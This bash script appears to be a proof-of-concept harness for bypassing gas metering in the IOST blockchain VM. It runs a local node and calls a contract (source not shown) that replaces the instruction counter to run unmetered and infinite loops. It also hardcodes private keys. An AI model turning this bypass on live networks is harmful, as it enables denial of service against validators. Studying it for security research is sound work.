#!/usr/bin/env bash
# Gas metering bypass: contract replaces _IOSTInstruction_counter.incr then loops.
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
PROD_KEY="1rANSfcRzr4HkhbUFZ7L1Zp69JZZHiDDq5v7dNSbbEqeU4jxy3fszV4HGiaLQEyqVpS1dKT9g7zCVRxBVzuiUzB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iw --expiration 90)
rm -rf /tmp/iw; mkdir -p /tmp/iw
sep() { echo; echo "===== $* ====="; }
rss() { awk '/VmRSS/{print $2}' /proc/"$(cat /tmp/node.pid)"/status 2>/dev/null; }
alive() { kill -0 "$(cat /tmp/node.pid)" 2>/dev/null && echo alive || echo dead; }

cat > /tmp/bp.yml <<YML
acc:
  id: producer000
  seckey: "$PROD_KEY"
  algorithm: ed25519
genesis: config/genesis
vm:
  jspath: vm/v8vm/v8/libjs/
  loglevel: ""
db:
  ldbpath: storageB
p2p:
  listenaddr: 127.0.0.1:30000
  seednodes: []
  chainid: 1020
  version: 1
  datapath: p2pB
  inboundConn: 20
  outboundConn: 10
  adminPort: 30005
rpc:
  enable: true
  gatewayaddr: 127.0.0.1:30001
  grpcaddr: 127.0.0.1:30002
  trytx: false
  exectx: false
  allowOrigins:
    - "*"
debug:
  listenaddr: 127.0.0.1:30003
log:
  filelog:
    path: logsB
    level: info
    enable: true
  consolelog:
    level: info
    enable: true
YML
rm -rf storageB p2pB logsB; mkdir -p storageB p2pB logsB
(./bin/iserver -f /tmp/bp.yml > nodeB.log 2>&1 & echo $! > /tmp/node.pid)
for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
sleep 6
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1
"${IW[@]}" account import producer000 "$PROD_KEY" 2>&1 | tail -1

sep "gas + ram for admin"
"${IW[@]}" sys gas-pledge 100 --account admin 2>&1 | tail -2
"${IW[@]}" sys ram-buy 100000 --account admin 2>&1 | tail -2

sep "publish Bypass"
OUT=$("${IW[@]}" publish scripts/bypass.js scripts/bypass.js.abi --account admin 2>&1)
echo "$OUT" | tail -8
CON=$(echo "$OUT" | grep -o 'Contract[1-9A-HJ-NP-Za-km-z]\{20,\}' | tail -1)
echo "CON=$CON"
sleep 3

callx() { # label method args
  local t0=$(date +%s%N)
  local out
  out=$(timeout 120 "${IW[@]}" call "$CON" "$2" "$3" --account admin 2>&1)
  local t1=$(date +%s%N)
  echo "[$1] ms=$(( (t1-t0)/1000000 ))"
  echo "$out" | grep -aE "statusCode|message|\"gasUsage\"|returns" | head -5
}
sep "A) control: ctrl(200000) - instrumented loop, expect out of gas"
callx ctrl ctrl '[200000]'

sep "B) neuter(200000) - replace incr via globalThis, then loop"
callx neuter neuter '[200000]'

sep "C) evalNeuter(200000) - replace incr via eval"
callx evalNeuter evalNeuter '[200000]'

sep "D) infinite() - neuter + while(true): deadline kill expected"
callx infinite infinite '[]'

sep "node $(alive) rss=$(rss) kB"
sep "block times around the calls (node log tail)"
tail -8 nodeB.log
